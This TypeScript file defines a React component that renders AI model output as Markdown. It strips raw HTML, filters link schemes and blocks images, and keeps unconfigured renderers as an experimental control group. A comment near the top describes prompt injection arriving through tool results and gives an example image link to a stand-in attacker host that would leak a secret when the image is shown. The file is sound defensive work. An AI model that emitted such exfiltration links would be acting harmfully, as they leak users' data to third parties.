"use client";

import { memo, useState } from "react";
import ReactMarkdown, { type Components, defaultUrlTransform } from "react-markdown";
import rehypeHighlight from "rehype-highlight";
import remarkGfm from "remark-gfm";
import { Streamdown } from "streamdown";

import { rehypeEvidence } from "@/lib/rehypeEvidence";

// the *-default engines are the libraries with no options, kept only as the 18d control group
export type MarkdownEngine = "react-markdown" | "streamdown" | "react-markdown-default" | "streamdown-default";

// Model output is untrusted (it may repeat a prompt injection from a tool result). Rules, for both engines:
// - raw HTML is never rendered (react-markdown escapes it by default; streamdown gets skipHtml)
// - only http(s), mailto and same-origin relative links; javascript:, data:, vbscript: are dropped
// - no images at all: rendering ![](https://attacker/?q=secret) would send the request the moment it is shown
function urlTransform(url: string): string {
  const safe = defaultUrlTransform(url);
  return safe.startsWith("/") || /^(https?:|mailto:)/i.test(safe) ? safe : "";
}

function Pre({ children, ...props }: React.ComponentProps<"pre">) {
  const [copied, setCopied] = useState(false);
  return (
    <div className="codeblock">
      <button
        type="button"
        className="copy secondary"
        aria-label="复制代码"
        onClick={(e) => {
          const code = e.currentTarget.parentElement?.querySelector("pre")?.textContent ?? "";
          void navigator.clipboard.writeText(code).then(() => {
            setCopied(true);
            setTimeout(() => setCopied(false), 1500);
          });
        }}
      >
        {copied ? "已复制" : "复制"}
      </button>
      <pre {...props}>{children}</pre>
    </div>
  );
}

const components: Components = {
  pre: Pre,
  a: ({ href, children, className }) =>
    href?.startsWith("/") ? (
      <a href={href} className={className}>
        {children}
      </a>
    ) : (
      <a href={href} className={className} target="_blank" rel="noopener noreferrer nofollow">
        {children}
      </a>
    ),
  img: ({ alt }) => <span className="blocked-image">[图片未加载: {alt || "无说明"}]</span>,
};

function Markdown({ text, repoId, engine = "react-markdown" }: { text: string; repoId: string; engine?: MarkdownEngine }) {
  const rehypePlugins = [[rehypeEvidence, { repoId }], rehypeHighlight] as never;
  if (engine === "react-markdown-default") return <ReactMarkdown remarkPlugins={[remarkGfm]}>{text}</ReactMarkdown>;
  if (engine === "streamdown-default") return <Streamdown>{text}</Streamdown>;
  if (engine === "streamdown") {
    return (
      <Streamdown
        skipHtml
        urlTransform={urlTransform}
        components={components}
        rehypePlugins={rehypePlugins}
        parseIncompleteMarkdown
      >
        {text}
      </Streamdown>
    );
  }
  return (
    <ReactMarkdown
      remarkPlugins={[remarkGfm]}
      rehypePlugins={rehypePlugins}
      urlTransform={urlTransform}
      components={components}
    >
      {text}
    </ReactMarkdown>
  );
}

export default memo(Markdown);
